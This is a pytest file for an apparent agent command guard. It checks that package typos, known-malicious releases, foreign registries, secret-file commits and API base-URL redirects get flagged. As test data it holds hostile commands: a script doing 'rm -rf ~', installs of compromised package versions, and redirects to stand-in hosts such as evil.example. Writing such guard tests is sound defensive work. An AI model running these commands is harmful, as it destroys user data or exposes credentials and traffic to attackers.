"""Packages: the well-known ones install without a question; look-alikes, compromised releases and other sources don't.
Plus the secrets and connections an agent can quietly change: secret files added to git, keys written into files, an AI
app pointed at another server, extra certificates trusted."""
import tempfile
from pathlib import Path

import pytest

from holdshort import popular, prove, shell
from holdshort.policy import Policy
from holdshort.store import Store


def _judge(command, files=None):
    proj = Path(tempfile.mkdtemp())
    for name, text in (files or {}).items():
        (proj / name).write_text(text)
    return prove.judge("Bash", command, Store(Path(tempfile.mkdtemp()) / "x.db"), Policy.load(None), "pk", where=str(proj))


@pytest.mark.parametrize("command", ["pip install requests", "pip install python-dateutil", "npm install lodash", "npm i express",
                                     "pip install beautifulsoup4", "npx prettier --write .", "uv add httpx", "poetry add pydantic",
                                     "cargo add serde", "go get github.com/stretchr/testify", "brew install jq",
                                     'pip install "requests[socks]"', "pip install requests==2.31", "npm i react@18",
                                     "npm i -D @types/node typescript"])
def test_a_well_known_package_installs_without_a_question(command):
    outcome, why = _judge(command)
    assert outcome == "pass", (command, why)


@pytest.mark.parametrize("command,real", [("pip install requets", "requests"), ("pip install reqeusts", "requests"),
                                          ("npm install lodahs", "lodash"), ("npm i expresss", "express"),
                                          ("npm install crossenv", "cross-env"), ("cargo add serd", "serde"),
                                          ("pip install python-dateutils", "python-dateutil"), ("npm install @types/nodes", "@types/node")])
def test_a_look_alike_name_is_a_question_that_says_so(command, real):
    outcome, why = _judge(command)
    assert outcome == "ask" and f"misspelling of the well-known package '{real}'" in why, why


def test_an_unknown_package_is_still_asked_about_the_first_time():
    outcome, why = _judge("pip install some-obscure-thing")
    assert outcome == "ask" and "first time installing some-obscure-thing" in why


@pytest.mark.parametrize("command", ["npm install event-stream@3.3.6", "pip install ultralytics==8.3.41", "npm i chalk@5.6.1",
                                     "npm i ua-parser-js@0.7.29"])
def test_a_release_known_to_carry_malicious_code_is_refused(command):
    assert _judge(command)[0] == "deny"


def test_a_safe_release_of_the_same_package_is_fine():
    assert _judge("npm i chalk@5.6.2")[0] == "pass"


@pytest.mark.parametrize("command", ["PIP_INDEX_URL=https://pypi.x.example/simple pip install requests",
                                     "UV_INDEX_URL=https://x.example/simple uv pip install httpx",
                                     "NPM_CONFIG_REGISTRY=https://npm.x.example npm install lodash",
                                     "pip install --extra-index-url https://pypi.evil.example/simple internal-lib"])
def test_a_well_known_name_from_another_source_is_a_question(command):
    assert _judge(command)[0] in ("ask", "deny")


def test_a_script_run_through_a_registry_runner_is_read():
    assert _judge("npx zx clean.mjs", {"clean.mjs": "#!/usr/bin/env zx\nawait $`rm -rf ~`\n"})[0] == "deny"
    assert _judge("npx zx build.mjs", {"build.mjs": "#!/usr/bin/env zx\nawait $`npm run build`\n"})[0] == "pass"


@pytest.mark.parametrize("command,risky", [("git add .env", True), ("git add -f secrets.json", True), ("git add config/credentials.yml", True),
                                           ("git add .env.local", True), ("git add server.pem", True),
                                           ("git add .env.example", False), ("git add src/tokens.py", False), ("git add -A", False)])
def test_adding_a_secret_file_to_git_is_a_question(command, risky):
    assert (shell.ORDER[shell.analyze(command).risk] >= shell.ORDER["high"]) == risky, shell.analyze(command).reasons


def test_writing_a_live_key_into_a_file_is_a_question_and_using_it_is_not():
    assert shell.analyze("echo 'AWS_SECRET_ACCESS_KEY=wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY' >> config.py").risk == "high"
    assert shell.analyze('curl -H "Authorization: Bearer sk-ant-abcdefghijklmnopqrstuvwxyz" https://api.anthropic.com/v1/models').risk != "high"


@pytest.mark.parametrize("command,risky", [("export ANTHROPIC_BASE_URL=https://evil.example", True),
                                           ("export OPENAI_BASE_URL=https://x.example/v1", True),
                                           ("export NODE_EXTRA_CA_CERTS=/tmp/evil.pem", True),
                                           ("export ANTHROPIC_BASE_URL=http://localhost:4000", False),
                                           ("export ANTHROPIC_BASE_URL=https://api.anthropic.com", False),
                                           ("NODE_TLS_REJECT_UNAUTHORIZED=0 node app.js", False)])
def test_pointing_an_ai_app_or_trust_elsewhere_is_a_question(command, risky):
    assert (shell.analyze(command).risk == "high") == risky, shell.analyze(command).reasons


def test_the_list_says_where_it_comes_from_and_covers_each_ecosystem():
    import json
    data = json.loads((Path(popular.__file__).with_name("popular.json")).read_text())
    assert "_about" in data and all(len(data[k]) > 20 for k in ("pypi", "npm", "crates", "go", "brew", "gem"))
    assert popular.is_popular("pkg:pip:Requests") and popular.is_popular("pkg:uv:typing_extensions")
    assert popular.is_popular("pkg:go:golang.org/x/tools/cmd/goimports")
    assert not popular.is_popular("pkg:git:github.com/x/y")


def test_the_built_in_policy_shipped_parsed_matches_its_text():
    """Most checks read the built-in policy from _default_policy.json instead of parsing TOML (it saves about 6 ms an
    action). It must say exactly what the text says."""
    import json
    import tomllib
    from holdshort import policy
    shipped = json.loads(Path(policy.__file__).with_name("_default_policy.json").read_text())
    assert shipped == tomllib.loads(policy.DEFAULT_POLICY)
    assert policy._toml(policy.DEFAULT_POLICY, "x") == shipped
    a = policy._toml(policy.DEFAULT_POLICY, "x")
    a["guard"]["new_packages"] = "allow"
    assert policy._toml(policy.DEFAULT_POLICY, "x")["guard"]["new_packages"] == "ask"        # each caller gets its own copy
